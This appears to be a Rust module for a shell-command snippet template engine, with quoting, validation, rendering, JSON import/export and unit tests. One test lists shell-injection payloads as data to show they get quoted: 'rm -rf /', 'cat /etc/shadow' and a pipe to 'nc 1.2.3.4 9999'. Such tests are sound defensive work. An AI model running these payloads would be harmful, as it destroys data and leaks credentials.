//! Reusable snippet and runbook template engine, validation, rendering, and JSON portability.

use crate::models::{Snippet, SnippetParam, SnippetRisk};
use anyhow::{Context, Result, anyhow, bail};
use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use uuid::Uuid;

/// Schema version for portable snippet JSON bundles.
pub const SNIPPET_EXPORT_VERSION: u32 = 1;

/// Fully rendered snippet ready for preview, terminal paste, or remote execution.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RenderedSnippet {
    /// Complete rendered shell command text.
    pub command: String,
    /// Non-empty, non-comment logical execution steps extracted from the template.
    pub steps: Vec<String>,
    /// Parameter names that bypassed POSIX quoting via `raw: true`.
    pub raw_params_used: Vec<String>,
    /// Risk classification copied from the source snippet.
    pub risk: SnippetRisk,
}

/// Portable JSON export/import envelope for dotfile sharing.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SnippetBundle {
    pub version: u32,
    pub exported_at: DateTime<Utc>,
    pub snippets: Vec<Snippet>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Token<'a> {
    Literal(&'a str),
    Placeholder(&'a str),
}

/// Returns `true` when `name` matches `[a-zA-Z_][a-zA-Z0-9_-]*`.
pub fn is_valid_param_name(name: &str) -> bool {
    let mut bytes = name.bytes();
    let Some(first) = bytes.next() else {
        return false;
    };
    if !(first.is_ascii_alphabetic() || first == b'_') {
        return false;
    }
    bytes.all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

/// POSIX single-quote `value`. Always wraps in single quotes; any embedded `'`
/// becomes `'\''` so metacharacters (`$()`, `` ` ``, `;`, `|`, newlines, etc.)
/// cannot be interpreted by a remote POSIX shell.
pub fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', r"'\''"))
}

fn tokenize(template: &str) -> Result<Vec<Token<'_>>> {
    let bytes = template.as_bytes();
    let len = bytes.len();
    let mut tokens = Vec::new();
    let mut i = 0;
    let mut lit_start = 0;

    while i < len {
        if i + 1 < len && bytes[i] == b'{' && bytes[i + 1] == b'{' {
            if i > lit_start {
                tokens.push(Token::Literal(&template[lit_start..i]));
            }
            let content_start = i + 2;
            let Some(close_rel) = template[content_start..].find("}}") else {
                bail!("unclosed '{{{{' placeholder in snippet template");
            };
            let raw_name = &template[content_start..content_start + close_rel];
            if raw_name.contains("{{") {
                bail!("unbalanced '{{{{' inside placeholder '{raw_name}'");
            }
            if !is_valid_param_name(raw_name) {
                bail!("invalid placeholder name '{raw_name}': expected [a-zA-Z_][a-zA-Z0-9_-]*");
            }
            tokens.push(Token::Placeholder(raw_name));
            i = content_start + close_rel + 2;
            lit_start = i;
        } else if i + 1 < len && bytes[i] == b'}' && bytes[i + 1] == b'}' {
            bail!("unmatched '}}}}' in snippet template");
        } else {
            i += 1;
        }
    }

    if lit_start < len {
        tokens.push(Token::Literal(&template[lit_start..]));
    }
    Ok(tokens)
}

/// Parse `body` and return deduplicated `{{param_name}}` placeholder names in
/// order of first appearance. Rejects unbalanced `{{` / `}}` and invalid names.
pub fn extract_placeholders(body: &str) -> Result<Vec<String>> {
    let tokens = tokenize(body)?;
    let mut seen = HashSet::new();
    let mut names = Vec::new();
    for token in tokens {
        if let Token::Placeholder(name) = token
            && seen.insert(name)
        {
            names.push(name.to_string());
        }
    }
    Ok(names)
}

/// Split a snippet template body into logical execution steps, merging
/// backslash line continuations and skipping blank lines and full-line `#`
/// comments.
pub fn split_steps(body: &str) -> Vec<String> {
    let normalized = body.replace("\r\n", "\n");
    let mut steps = Vec::new();
    let mut current = String::new();

    for raw_line in normalized.split('\n') {
        let trimmed = raw_line.trim();
        if current.is_empty() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            continue;
        }

        let trimmed_end = raw_line.trim_end();
        let trailing_backslashes = trimmed_end
            .bytes()
            .rev()
            .take_while(|&b| b == b'\\')
            .count();
        let continues = trailing_backslashes % 2 == 1;

        if continues {
            let without_bs = &trimmed_end[..trimmed_end.len() - 1];
            if current.is_empty() {
                current.push_str(without_bs.trim_start());
            } else {
                current.push('\n');
                current.push_str(without_bs);
            }
        } else {
            if current.is_empty() {
                current.push_str(trimmed);
            } else {
                current.push('\n');
                current.push_str(trimmed_end);
            }
            if !current.trim().is_empty() {
                steps.push(std::mem::take(&mut current));
            } else {
                current.clear();
            }
        }
    }

    if !current.trim().is_empty() {
        steps.push(current.trim().to_string());
    }

    steps
}

/// Validate snippet metadata, template syntax, parameter declarations, and
/// default values against `choices`.
pub fn validate_snippet(snippet: &Snippet) -> Result<()> {
    let name = snippet.name.trim();
    if name.is_empty() {
        bail!("snippet name cannot be empty");
    }
    if name.chars().any(|c| c.is_control()) {
        bail!("snippet name cannot contain control characters");
    }

    if snippet.body.trim().is_empty() {
        bail!("snippet body cannot be empty");
    }
    if split_steps(&snippet.body).is_empty() {
        bail!("snippet body must contain at least one executable command");
    }

    // Validate placeholder syntax and names across the entire body.
    let _ = extract_placeholders(&snippet.body)?;

    // Validate parameter declarations.
    let mut seen_params = HashSet::new();
    for param in &snippet.params {
        if !is_valid_param_name(&param.name) {
            bail!(
                "invalid parameter name '{}': expected [a-zA-Z_][a-zA-Z0-9_-]*",
                param.name
            );
        }
        if !seen_params.insert(param.name.as_str()) {
            bail!("duplicate parameter declaration '{}'", param.name);
        }
        if let Some(default) = &param.default {
            if default.contains('\0') {
                bail!(
                    "default value for parameter '{}' contains a NUL byte",
                    param.name
                );
            }
            if !param.choices.is_empty() && !param.choices.iter().any(|c| c == default) {
                bail!(
                    "default value '{}' for parameter '{}' is not in allowed choices [{}]",
                    default,
                    param.name,
                    param.choices.join(", ")
                );
            }
        }
    }

    Ok(())
}

/// Render `snippet` using `supplied` parameter values.
///
/// Resolution order per placeholder:
/// 1. `supplied` value
/// 2. Declared `param.default`
/// 3. Error when required (or undeclared), otherwise `""`
///
/// Security invariant: every substituted value is POSIX single-quoted with
/// [`shell_quote`] unless the declared parameter explicitly sets `raw: true`.
pub fn render_snippet(
    snippet: &Snippet,
    supplied: &HashMap<String, String>,
) -> Result<RenderedSnippet> {
    validate_snippet(snippet)?;

    let param_map: HashMap<&str, &SnippetParam> = snippet
        .params
        .iter()
        .map(|p| (p.name.as_str(), p))
        .collect();

    let placeholders = extract_placeholders(&snippet.body)?;
    let mut resolved: HashMap<String, String> = HashMap::with_capacity(placeholders.len());
    let mut raw_params_used = Vec::new();

    for name in &placeholders {
        let decl = param_map.get(name.as_str()).copied();
        let required = decl.is_none_or(|p| p.required);
        let raw_mode = decl.is_some_and(|p| p.raw);

        let value: &str = if let Some(v) = supplied.get(name) {
            v.as_str()
        } else if let Some(default) = decl.and_then(|p| p.default.as_deref()) {
            default
        } else if required {
            bail!("missing required parameter '{name}'");
        } else {
            ""
        };

        if value.contains('\0') {
            bail!("parameter '{name}' contains a NUL byte");
        }

        if let Some(param) = decl
            && !param.choices.is_empty()
            && !param.choices.iter().any(|c| c == value)
        {
            bail!(
                "invalid value '{}' for parameter '{}': expected one of [{}]",
                value,
                name,
                param.choices.join(", ")
            );
        }

        let substituted = if raw_mode {
            raw_params_used.push(name.clone());
            value.to_string()
        } else {
            shell_quote(value)
        };
        resolved.insert(name.clone(), substituted);
    }

    let command = substitute_template(&snippet.body, &resolved)?;
    let step_templates = split_steps(&snippet.body);
    let mut steps = Vec::with_capacity(step_templates.len());
    for step_tpl in &step_templates {
        steps.push(substitute_template(step_tpl, &resolved)?);
    }

    Ok(RenderedSnippet {
        command,
        steps,
        raw_params_used,
        risk: snippet.risk,
    })
}

fn substitute_template(template: &str, resolved: &HashMap<String, String>) -> Result<String> {
    let tokens = tokenize(template)?;
    let mut out = String::with_capacity(template.len());
    for token in tokens {
        match token {
            Token::Literal(text) => out.push_str(text),
            Token::Placeholder(name) => {
                let value = resolved
                    .get(name)
                    .ok_or_else(|| anyhow!("missing resolved value for parameter '{name}'"))?;
                out.push_str(value);
            }
        }
    }
    Ok(out)
}

/// Parse a CLI `--param name[:default][:raw]` specification into a [`SnippetParam`].
///
/// Examples:
/// - `service` -> required, quoted
/// - `lines:100` -> default `"100"`, optional, quoted
/// - `url:http://localhost:8080` -> default `"http://localhost:8080"`, optional, quoted
/// - `flags:raw` or `flags::raw` -> required, raw
/// - `flags:-la:raw` -> default `"-la"`, optional, raw
pub fn parse_param_spec(spec: &str) -> Result<SnippetParam> {
    let (name, rest) = match spec.split_once(':') {
        Some((n, r)) => (n, Some(r)),
        None => (spec, None),
    };

    if !is_valid_param_name(name) {
        bail!("invalid parameter name '{name}': expected [a-zA-Z_][a-zA-Z0-9_-]*");
    }

    let (default, raw) = match rest {
        None | Some("") => (None, false),
        Some("raw") => (None, true),
        Some(r) => {
            if let Some(before_raw) = r.strip_suffix(":raw") {
                if before_raw.is_empty() {
                    (None, true)
                } else {
                    (Some(before_raw.to_string()), true)
                }
            } else {
                (Some(r.to_string()), false)
            }
        }
    };

    Ok(SnippetParam {
        name: name.to_string(),
        description: None,
        required: default.is_none(),
        default,
        choices: Vec::new(),
        raw,
    })
}

/// Synchronize parameter declarations with placeholders present in `body`.
///
/// Existing metadata is preserved for placeholders still in `body`, `overrides`
/// replace matching entries, and any newly discovered placeholders are added as
/// required, quoted parameters.
pub fn sync_params_with_body(
    body: &str,
    existing: &[SnippetParam],
    overrides: &[SnippetParam],
) -> Result<Vec<SnippetParam>> {
    let placeholders = extract_placeholders(body)?;
    let mut by_name: HashMap<String, SnippetParam> = existing
        .iter()
        .cloned()
        .map(|p| (p.name.clone(), p))
        .collect();

    let mut override_seen = HashSet::new();
    for ov in overrides {
        if !override_seen.insert(ov.name.as_str()) {
            bail!("duplicate --param '{}'", ov.name);
        }
        by_name.insert(ov.name.clone(), ov.clone());
    }

    let mut out = Vec::new();
    let mut added = HashSet::new();
    for name in placeholders {
        added.insert(name.clone());
        if let Some(param) = by_name.remove(&name) {
            out.push(param);
        } else {
            out.push(SnippetParam {
                name,
                description: None,
                default: None,
                required: true,
                choices: Vec::new(),
                raw: false,
            });
        }
    }

    // Reject explicit overrides that do not correspond to any placeholder in body.
    for ov in overrides {
        if !added.contains(&ov.name) {
            bail!(
                "parameter '{}' is declared via --param but not referenced as '{{{{{}}}}}' in snippet body",
                ov.name,
                ov.name
            );
        }
    }

    Ok(out)
}

/// Filter snippets by optional tag (case-insensitive) and optional substring
/// query matching name, description, body, or tags.
pub fn filter_snippets(
    snippets: Vec<Snippet>,
    tag: Option<&str>,
    query: Option<&str>,
) -> Vec<Snippet> {
    let tag_lc = tag.map(str::to_ascii_lowercase);
    let query_lc = query.map(str::to_ascii_lowercase);

    snippets
        .into_iter()
        .filter(|s| {
            if let Some(ref t) = tag_lc
                && !s.tags.iter().any(|st| st.to_ascii_lowercase() == *t)
            {
                return false;
            }
            if let Some(ref q) = query_lc {
                let in_name = s.name.to_ascii_lowercase().contains(q);
                let in_body = s.body.to_ascii_lowercase().contains(q);
                let in_desc = s
                    .description
                    .as_deref()
                    .is_some_and(|d| d.to_ascii_lowercase().contains(q));
                let in_tags = s.tags.iter().any(|st| st.to_ascii_lowercase().contains(q));
                if !(in_name || in_body || in_desc || in_tags) {
                    return false;
                }
            }
            true
        })
        .collect()
}

/// Serialize `snippets` into a pretty-printed portable JSON bundle.
pub fn export_snippets_json(snippets: &[Snippet]) -> Result<String> {
    let bundle = SnippetBundle {
        version: SNIPPET_EXPORT_VERSION,
        exported_at: Utc::now(),
        snippets: snippets.to_vec(),
    };
    serde_json::to_string_pretty(&bundle).context("failed to serialize snippets to JSON")
}

#[derive(Debug, Deserialize)]
struct ImportBundle {
    version: u32,
    snippets: Vec<ImportSnippet>,
}

#[derive(Debug, Deserialize)]
struct ImportSnippet {
    #[serde(default)]
    id: Option<Uuid>,
    name: String,
    #[serde(default)]
    description: Option<String>,
    body: String,
    #[serde(default)]
    params: Vec<SnippetParam>,
    #[serde(default)]
    tags: Vec<String>,
    #[serde(default)]
    risk: SnippetRisk,
    #[serde(default)]
    usage_count: u64,
    #[serde(default)]
    last_used: Option<DateTime<Utc>>,
    #[serde(default)]
    created_at: Option<DateTime<Utc>>,
    #[serde(default)]
    updated_at: Option<DateTime<Utc>>,
}

impl ImportSnippet {
    fn into_snippet(self) -> Snippet {
        let now = Utc::now();
        Snippet {
            id: self.id.unwrap_or_else(Uuid::new_v4),
            name: self.name,
            description: self.description,
            body: self.body,
            params: self.params,
            tags: self.tags,
            risk: self.risk,
            usage_count: self.usage_count,
            last_used: self.last_used,
            created_at: self.created_at.unwrap_or(now),
            updated_at: self.updated_at.unwrap_or(now),
        }
    }
}

/// Deserialize and validate snippets from either a [`SnippetBundle`] JSON object
/// or a plain JSON array of snippet objects.
pub fn import_snippets_json(raw: &str) -> Result<Vec<Snippet>> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        bail!("snippet import input is empty");
    }

    let raw_items: Vec<ImportSnippet> = if trimmed.starts_with('[') {
        serde_json::from_str(trimmed).context("failed to parse snippet JSON array")?
    } else {
        let bundle: ImportBundle =
            serde_json::from_str(trimmed).context("failed to parse snippet JSON bundle")?;
        if bundle.version == 0 || bundle.version > SNIPPET_EXPORT_VERSION {
            bail!(
                "unsupported snippet bundle version {} (supported: 1..={})",
                bundle.version,
                SNIPPET_EXPORT_VERSION
            );
        }
        bundle.snippets
    };

    let mut seen_names = HashSet::new();
    let mut snippets = Vec::with_capacity(raw_items.len());
    for item in raw_items {
        let snippet = item.into_snippet();
        validate_snippet(&snippet)
            .with_context(|| format!("invalid imported snippet '{}'", snippet.name))?;
        if !seen_names.insert(snippet.name.clone()) {
            bail!("duplicate snippet name '{}' in import file", snippet.name);
        }
        snippets.push(snippet);
    }

    Ok(snippets)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn make_snippet(body: &str, params: Vec<SnippetParam>, risk: SnippetRisk) -> Snippet {
        Snippet::new(
            "test-snippet".to_string(),
            body.to_string(),
            Some("test description".to_string()),
            params,
            vec!["ops".to_string()],
            risk,
        )
    }

    fn param(name: &str, default: Option<&str>, required: bool, raw: bool) -> SnippetParam {
        SnippetParam {
            name: name.to_string(),
            description: None,
            default: default.map(str::to_string),
            required,
            choices: Vec::new(),
            raw,
        }
    }

    #[test]
    fn extract_placeholders_deduplicates_in_order_and_allows_single_braces() {
        let body =
            "awk '{print $1}' /var/log/{{file}} && grep {{pattern}} /var/log/{{file}} ${HOME}";
        let names = extract_placeholders(body).unwrap();
        assert_eq!(names, vec!["file", "pattern"]);
    }

    #[test]
    fn extract_placeholders_accepts_underscores_and_hyphens() {
        let names = extract_placeholders("echo {{_a1}} {{foo-bar_2}}").unwrap();
        assert_eq!(names, vec!["_a1", "foo-bar_2"]);
    }

    #[test]
    fn extract_placeholders_rejects_unbalanced_and_invalid_names() {
        let bad_cases = [
            "echo {{unclosed",
            "echo {{unclosed}",
            "echo stray}}",
            "echo {{}}",
            "echo {{1starts_with_digit}}",
            "echo {{-starts_with_dash}}",
            "echo {{has space}}",
            "echo {{bad$char}}",
            "echo {{a{{b}}}}",
            "echo {{{nested}}}",
            "echo {{ok}} }}",
        ];
        for body in bad_cases {
            assert!(
                extract_placeholders(body).is_err(),
                "expected error for template: {body}"
            );
        }
    }

    #[test]
    fn render_snippet_quotes_shell_injection_payloads() {
        let snippet = make_snippet(
            "journalctl -u {{service}} --grep {{pattern}}",
            vec![
                param("service", None, true, false),
                param("pattern", None, true, false),
            ],
            SnippetRisk::Readonly,
        );

        let attacks = [
            ("$(rm -rf /)", "'$(rm -rf /)'"),
            ("; cat /etc/shadow", "'; cat /etc/shadow'"),
            ("`whoami`", "'`whoami`'"),
            ("foo'bar", r"'foo'\''bar'"),
            ("line1\nrm -rf /", "'line1\nrm -rf /'"),
            (
                "a && b || c | nc 1.2.3.4 9999",
                "'a && b || c | nc 1.2.3.4 9999'",
            ),
        ];

        for (payload, expected_quoted) in attacks {
            let mut supplied = HashMap::new();
            supplied.insert("service".to_string(), "nginx".to_string());
            supplied.insert("pattern".to_string(), payload.to_string());

            let rendered = render_snippet(&snippet, &supplied).unwrap();
            assert_eq!(
                rendered.command,
                format!("journalctl -u 'nginx' --grep {expected_quoted}")
            );
            assert!(rendered.raw_params_used.is_empty());
            assert_eq!(rendered.steps.len(), 1);
            assert_eq!(rendered.steps[0], rendered.command);
        }
    }

    #[test]
    fn render_snippet_rejects_nul_byte() {
        let snippet = make_snippet("echo {{msg}}", vec![], SnippetRisk::Readonly);
        let mut supplied = HashMap::new();
        supplied.insert("msg".to_string(), "hello\0world".to_string());
        assert!(render_snippet(&snippet, &supplied).is_err());
    }

    #[test]
    fn render_snippet_tracks_raw_opt_out_and_skips_quoting() {
        let snippet = make_snippet(
            "ls {{flags}} {{path}} && echo {{flags}}",
            vec![
                param("flags", Some("-la --color=never"), false, true),
                param("path", Some("/var/log"), false, false),
            ],
            SnippetRisk::Readonly,
        );

        let rendered = render_snippet(&snippet, &HashMap::new()).unwrap();
        assert_eq!(
            rendered.command,
            "ls -la --color=never '/var/log' && echo -la --color=never"
        );
        // Deduplicated even though {{flags}} appeared twice.
        assert_eq!(rendered.raw_params_used, vec!["flags"]);
        assert_eq!(rendered.risk, SnippetRisk::Readonly);
    }

    #[test]
    fn render_snippet_missing_required_param_fails() {
        let snippet = make_snippet(
            "systemctl restart {{service}}",
            vec![param("service", None, true, false)],
            SnippetRisk::Mutating,
        );
        let err = render_snippet(&snippet, &HashMap::new()).unwrap_err();
        assert!(err.to_string().contains("service"));
    }

    #[test]
    fn render_snippet_optional_param_without_default_substitutes_empty_quoted() {
        let snippet = make_snippet(
            "echo {{msg}}",
            vec![param("msg", None, false, false)],
            SnippetRisk::Readonly,
        );
        let rendered = render_snippet(&snippet, &HashMap::new()).unwrap();
        assert_eq!(rendered.command, "echo ''");
    }

    #[test]
    fn validate_and_render_enforce_choices() {
        let mut bad_default = param("env", Some("qa"), false, false);
        bad_default.choices = vec!["staging".to_string(), "prod".to_string()];
        let snippet_bad = make_snippet("deploy {{env}}", vec![bad_default], SnippetRisk::Mutating);
        assert!(validate_snippet(&snippet_bad).is_err());

        let mut good_param = param("env", Some("staging"), false, false);
        good_param.choices = vec!["staging".to_string(), "prod".to_string()];
        let snippet = make_snippet("deploy {{env}}", vec![good_param], SnippetRisk::Mutating);
        validate_snippet(&snippet).unwrap();

        let rendered_default = render_snippet(&snippet, &HashMap::new()).unwrap();
        assert_eq!(rendered_default.command, "deploy 'staging'");

        let mut invalid_supplied = HashMap::new();
        invalid_supplied.insert("env".to_string(), "dev".to_string());
        assert!(render_snippet(&snippet, &invalid_supplied).is_err());
    }

    #[test]
    fn multi_step_splitting_preserves_continuations_and_ignores_comments_and_param_newlines() {
        let body = "\
# Step 1: validate config
nginx -t

# Step 2: reload service
systemctl reload {{service}}
echo \\
  {{note}}
";
        let snippet = make_snippet(
            body,
            vec![
                param("service", None, true, false),
                param("note", None, true, false),
            ],
            SnippetRisk::Mutating,
        );
        let mut supplied = HashMap::new();
        supplied.insert("service".to_string(), "nginx".to_string());
        supplied.insert("note".to_string(), "line-a\nline-b".to_string());

        let rendered = render_snippet(&snippet, &supplied).unwrap();
        assert_eq!(rendered.steps.len(), 3);
        assert_eq!(rendered.steps[0], "nginx -t");
        assert_eq!(rendered.steps[1], "systemctl reload 'nginx'");
        assert_eq!(rendered.steps[2], "echo \n  'line-a\nline-b'");
    }

    #[test]
    fn validate_snippet_rejects_empty_or_comment_only() {
        let empty_name = Snippet::new(
            "   ".to_string(),
            "uptime".to_string(),
            None,
            vec![],
            vec![],
            SnippetRisk::Readonly,
        );
        assert!(validate_snippet(&empty_name).is_err());

        let comment_only = make_snippet("# just a comment\n   \n", vec![], SnippetRisk::Readonly);
        assert!(validate_snippet(&comment_only).is_err());
    }

    #[test]
    fn parse_param_spec_handles_all_forms() {
        let p1 = parse_param_spec("service").unwrap();
        assert_eq!(p1.name, "service");
        assert_eq!(p1.default, None);
        assert!(p1.required);
        assert!(!p1.raw);

        let p2 = parse_param_spec("lines:100").unwrap();
        assert_eq!(p2.name, "lines");
        assert_eq!(p2.default.as_deref(), Some("100"));
        assert!(!p2.required);
        assert!(!p2.raw);

        let p3 = parse_param_spec("url:http://127.0.0.1:8080").unwrap();
        assert_eq!(p3.default.as_deref(), Some("http://127.0.0.1:8080"));
        assert!(!p3.raw);

        let p4 = parse_param_spec("flags:raw").unwrap();
        assert_eq!(p4.default, None);
        assert!(p4.required);
        assert!(p4.raw);

        let p5 = parse_param_spec("flags::raw").unwrap();
        assert_eq!(p5.default, None);
        assert!(p5.required);
        assert!(p5.raw);

        let p6 = parse_param_spec("flags:-la:raw").unwrap();
        assert_eq!(p6.default.as_deref(), Some("-la"));
        assert!(!p6.required);
        assert!(p6.raw);

        assert!(parse_param_spec("123bad").is_err());
    }

    #[test]
    fn export_and_import_json_round_trip_and_validation() {
        let s1 = make_snippet("df -h", vec![], SnippetRisk::Readonly);
        let mut s2 = make_snippet(
            "systemctl restart {{svc}}",
            vec![param("svc", Some("nginx"), false, false)],
            SnippetRisk::Mutating,
        );
        s2.name = "restart-svc".to_string();

        let json = export_snippets_json(&[s1.clone(), s2.clone()]).unwrap();
        let imported = import_snippets_json(&json).unwrap();
        assert_eq!(imported.len(), 2);
        assert_eq!(imported[0].name, s1.name);
        assert_eq!(imported[1].name, s2.name);
        assert_eq!(imported[1].params, s2.params);

        // Minimal hand-written JSON array also imports cleanly.
        let minimal = r#"[{"name":"uptime","body":"uptime"}]"#;
        let from_array = import_snippets_json(minimal).unwrap();
        assert_eq!(from_array.len(), 1);
        assert_eq!(from_array[0].name, "uptime");
        assert_eq!(from_array[0].risk, SnippetRisk::Readonly);

        // Invalid placeholder in import is rejected.
        let bad_tpl = r#"[{"name":"broken","body":"echo {{unclosed"}]"#;
        assert!(import_snippets_json(bad_tpl).is_err());

        // Unsupported version is rejected.
        let bad_ver = r#"{"version":99,"snippets":[]}"#;
        assert!(import_snippets_json(bad_ver).is_err());

        // Duplicate names in same file are rejected.
        let dup = r#"[{"name":"dup","body":"uptime"},{"name":"dup","body":"df -h"}]"#;
        assert!(import_snippets_json(dup).is_err());
    }
}
